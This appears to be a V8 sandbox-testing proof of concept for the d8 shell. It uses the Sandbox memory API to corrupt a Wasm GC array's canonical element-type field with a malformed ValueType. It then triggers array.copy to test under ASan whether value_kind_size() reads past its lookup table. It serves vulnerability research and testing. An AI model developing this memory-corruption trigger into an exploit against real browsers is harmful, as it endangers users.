// Isolated, test-API-only diagnostic for malformed WasmArray type metadata.
// Never run in a public Chrome build or against a challenge service.
// This intentionally asks ASan whether an invalid numeric ValueType makes
// value_kind_size() read past its native lookup table before array.copy.

d8.file.execute('pocs/lib/wasm-module-builder.js');
if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function') {
  throw new Error('requires isolated --sandbox-testing d8');
}
const kHeapObjectTag = 1;
const kMapOffset = 0;
const kMapTypeInfoOffset = 0x14;
const kCanonicalElementTypeOffset = 0x8;
const memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));
function ptr(obj) { return Sandbox.getAddressOf(obj) + kHeapObjectTag; }
function get32(address) {
  return memory.getUint32(address - kHeapObjectTag, true);
}
function set32(address, value) {
  memory.setUint32(address - kHeapObjectTag, value >>> 0, true);
}

const builder = new WasmModuleBuilder();
const $u8arr = builder.addArray(kWasmI8, {mutability: true});
builder.addFunction('alloc_u8', makeSig([kWasmI32], [wasmRefType($u8arr)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $u8arr])
    .exportFunc();
builder.addFunction(
    'copy_u8',
    makeSig([wasmRefType($u8arr), kWasmI32, wasmRefType($u8arr), kWasmI32,
             kWasmI32], []))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
              kExprLocalGet, 3, kExprLocalGet, 4, kGCPrefix, kExprArrayCopy,
              $u8arr, $u8arr])
    .exportFunc();

const instance = builder.instantiate();
const {alloc_u8, copy_u8} = instance.exports;
print('TIERUP: request TurboFan for copy_u8 (function index 1)');
%WasmTierUpFunction(copy_u8);
const dst = alloc_u8(64);
const src = alloc_u8(64);
const dst_map = get32(ptr(dst) + kMapOffset);
const type_info = get32(dst_map + kMapTypeInfoOffset);
const src_map = get32(ptr(src) + kMapOffset);
if (get32(src_map + kMapTypeInfoOffset) !== type_info) {
  throw new Error('expected canonical i8 type info shared by these arrays');
}
const field = type_info + kCanonicalElementTypeOffset;
const original = get32(field);
// Keep TypeKind numeric and use the maximum 21-bit payload. The resulting
// numeric-kind index is far beyond the fixed value-kind-size table.
const malformedNumericType = 0x1fffff00;
print('TYPE_TABLE_OOB_TEST: old=', original,
      'new=0x' + malformedNumericType.toString(16),
      '(numeric-kind index exceeds fixed lookup table)');
set32(field, malformedNumericType);
print('TRIGGER: validated i8 array.copy length=64 (C helper path)');
copy_u8(dst, 0, src, 0, 64);
set32(field, original);
print('RETURNED_NORMALLY: ASan did not report a fault');